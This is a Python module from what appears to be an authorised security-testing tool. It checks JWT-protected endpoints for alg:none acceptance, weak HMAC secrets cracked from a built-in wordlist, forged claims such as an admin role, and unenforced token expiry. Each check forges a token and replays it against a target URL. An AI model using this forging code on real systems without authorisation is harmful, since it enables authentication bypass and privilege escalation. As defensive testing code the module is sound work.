"""
JWT / authentication engine.

Mechanical, well-understood JWT attacks that don't need an LLM, just
correct crypto and claim manipulation:

  - alg:none bypass: re-encode a captured token with `alg` set to "none"
    and the signature stripped. Some JWT libraries/configurations still
    accept this as valid if the server doesn't pin the expected algorithm.
  - weak HMAC secret brute force: for an HS256/384/512-signed token, try a
    wordlist of common/weak secrets and see if any reproduces the token's
    actual signature - if so, the secret is crackable and an attacker can
    forge arbitrary tokens.
  - claim tampering via alg:none: once alg:none is confirmed accepted,
    arbitrary claims (role, user id, exp) can be freely modified, since
    there's no signature to invalidate.
  - expiry bypass: forges a token with a far-future (or missing) `exp`
    claim via whichever bypass is available, to test whether the server
    actually enforces token expiry at all.

All of this operates on a token already captured by a normal login flow -
this engine does not attempt to steal a session or impersonate login
credentials.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import time
from dataclasses import dataclass, field
from typing import Callable

from testing.http_client import HttpResult, TesterHttpClient

COMMON_WEAK_SECRETS = [
    "secret", "password", "123456", "changeme", "default", "admin",
    "key", "jwt_secret", "jwtsecret", "your-256-bit-secret", "test",
    "development", "supersecret", "", "qwerty", "letmein",
]


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _b64url_decode(s: str) -> bytes:
    padding = "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + padding)


def decode_jwt_parts(token: str) -> tuple[dict, dict, str]:
    """Splits a JWT into (header, payload, signature_b64) without verifying
    anything - just base64url + JSON decoding of the first two segments."""
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError(f"Not a 3-part JWT: {token!r}")
    header = json.loads(_b64url_decode(parts[0]))
    payload = json.loads(_b64url_decode(parts[1]))
    return header, payload, parts[2]


def build_alg_none_token(payload: dict, header_typ: str = "JWT") -> str:
    """Builds a token with alg=none and an empty signature segment - the
    classic bypass for servers that don't pin the expected algorithm."""
    header = {"alg": "none", "typ": header_typ}
    header_b64 = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{header_b64}.{payload_b64}."


def build_hs256_token(payload: dict, secret: str, header_typ: str = "JWT") -> str:
    header = {"alg": "HS256", "typ": header_typ}
    header_b64 = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{header_b64}.{payload_b64}.{_b64url_encode(sig)}"


def brute_force_hs256_secret(token: str, wordlist: list = None) -> str | None:
    """For an HS256-signed token, tries each candidate secret and returns
    the first one that reproduces the token's actual signature, or None if
    none in the wordlist matches. Pure local computation - no requests are
    sent, so this needs no scope/gateway check (it's not touching the
    target at all until the result is used to forge and replay a token)."""
    header, payload, sig_b64 = decode_jwt_parts(token)
    if header.get("alg") != "HS256":
        return None
    parts = token.split(".")
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    actual_sig = _b64url_decode(sig_b64)

    for secret in wordlist or COMMON_WEAK_SECRETS:
        candidate_sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
        if hmac.compare_digest(candidate_sig, actual_sig):
            return secret
    return None


@dataclass
class JwtFinding:
    technique: str  # "alg_none" | "weak_secret" | "expiry_bypass"
    verdict: str  # "likely_vulnerable" | "likely_safe" | "inconclusive"
    reasons: list = field(default_factory=list)
    forged_token: str | None = None
    test_result: HttpResult | None = None


def test_alg_none_bypass(
    client: TesterHttpClient,
    url: str,
    original_token: str,
    is_authenticated: Callable[[HttpResult], bool],
    technique_tags: set,
    method: str = "GET",
    auth_header_template: str = "Bearer {token}",
    tampered_payload: dict | None = None,
) -> JwtFinding:
    """Replays the endpoint with an alg:none version of the token (same
    claims by default, or `tampered_payload` to also test claim tampering
    in the same request - e.g. changing a 'role' claim to 'admin')."""
    _, payload, _ = decode_jwt_parts(original_token)
    forged_payload = tampered_payload if tampered_payload is not None else payload
    forged_token = build_alg_none_token(forged_payload)

    result = client.request(
        method, url, technique_tags,
        headers={"Authorization": auth_header_template.format(token=forged_token)},
        note="JWT alg:none bypass test"
        + (" with tampered claims" if tampered_payload is not None else ""),
    )

    if is_authenticated(result):
        verdict = "likely_vulnerable"
        reasons = [
            "server accepted a token with alg:none and no signature as "
            "authenticated - the algorithm is not pinned server-side, so "
            "ANY claim in the token (user id, role, etc.) can be forged "
            "freely with no cryptographic secret needed at all"
        ]
    else:
        verdict = "likely_safe"
        reasons = ["server correctly rejected the alg:none forged token"]

    return JwtFinding(
        technique="alg_none", verdict=verdict, reasons=reasons,
        forged_token=forged_token, test_result=result,
    )


def test_weak_secret(
    client: TesterHttpClient,
    url: str,
    original_token: str,
    is_authenticated: Callable[[HttpResult], bool],
    technique_tags: set,
    method: str = "GET",
    auth_header_template: str = "Bearer {token}",
    tampered_payload: dict | None = None,
    wordlist: list = None,
) -> JwtFinding:
    """Brute-forces the HMAC secret locally (no requests sent for the
    brute-force itself), then - only if a secret is actually found - sends
    exactly one request with a freshly forged, validly-signed token to
    confirm the server accepts it. Returns 'inconclusive' without sending
    any request if the token isn't HS256-signed or no secret in the
    wordlist matches, since there's nothing meaningful to test against the
    live target in that case."""
    header, payload, _ = decode_jwt_parts(original_token)
    if header.get("alg") not in ("HS256",):
        return JwtFinding(
            technique="weak_secret", verdict="inconclusive",
            reasons=[f"token alg is {header.get('alg')!r}, not HS256 - weak-secret "
                     f"brute force only applies to HMAC-signed tokens"],
        )

    secret = brute_force_hs256_secret(original_token, wordlist)
    if secret is None:
        return JwtFinding(
            technique="weak_secret", verdict="likely_safe",
            reasons=[f"none of {len(wordlist or COMMON_WEAK_SECRETS)} common weak "
                     f"secrets reproduced the token's signature"],
        )

    forged_payload = tampered_payload if tampered_payload is not None else payload
    forged_token = build_hs256_token(forged_payload, secret)
    result = client.request(
        method, url, technique_tags,
        headers={"Authorization": auth_header_template.format(token=forged_token)},
        note=f"JWT weak-secret test: forged token re-signed with cracked secret {secret!r}",
    )

    if is_authenticated(result):
        verdict = "likely_vulnerable"
        reasons = [
            f"HMAC secret {secret!r} reproduces the token's real signature, "
            f"and a freshly forged token signed with it was accepted as "
            f"authenticated - any claim can be forged (confirmed signature "
            f"crack, not just a guess)"
        ]
    else:
        verdict = "inconclusive"
        reasons = [
            f"secret {secret!r} reproduced the original signature, but a "
            f"freshly forged token using it was NOT accepted - check "
            f"whether other validation (e.g. a token blocklist) is in play"
        ]

    return JwtFinding(
        technique="weak_secret", verdict=verdict, reasons=reasons,
        forged_token=forged_token, test_result=result,
    )


def test_expiry_enforcement(
    client: TesterHttpClient,
    url: str,
    original_token: str,
    is_authenticated: Callable[[HttpResult], bool],
    technique_tags: set,
    method: str = "GET",
    auth_header_template: str = "Bearer {token}",
) -> JwtFinding:
    """Forges a token identical to the original but with `exp` set far in
    the past, via the alg:none bypass (the only forging method that needs
    no cracked secret). If the server still authenticates it, expiry isn't
    being enforced server-side at all.

    Note: this specifically tests expiry ENFORCEMENT, and necessarily goes
    through the alg:none path to do so without a cracked secret - if
    alg:none itself is already rejected, this correctly reports
    inconclusive rather than wrongly blaming expiry handling for a
    rejection that was actually caused by algorithm pinning.
    """
    _, payload, _ = decode_jwt_parts(original_token)
    expired_payload = dict(payload)
    expired_payload["exp"] = int(time.time()) - 3600  # expired 1 hour ago
    forged_token = build_alg_none_token(expired_payload)

    result = client.request(
        method, url, technique_tags,
        headers={"Authorization": auth_header_template.format(token=forged_token)},
        note="JWT expiry test: alg:none token with exp 1 hour in the past",
    )

    if is_authenticated(result):
        verdict = "likely_vulnerable"
        reasons = [
            "an explicitly expired token (exp 1 hour in the past) was "
            "still accepted as authenticated"
        ]
    else:
        verdict = "inconclusive"
        reasons = [
            "expired token was rejected, but this test relies on the "
            "alg:none bypass to forge the token - if alg:none itself is "
            "rejected independent of expiry, this result doesn't tell us "
            "whether expiry specifically is enforced; run "
            "test_alg_none_bypass first to disambiguate"
        ]

    return JwtFinding(
        technique="expiry_bypass", verdict=verdict, reasons=reasons,
        forged_token=forged_token, test_result=result,
    )
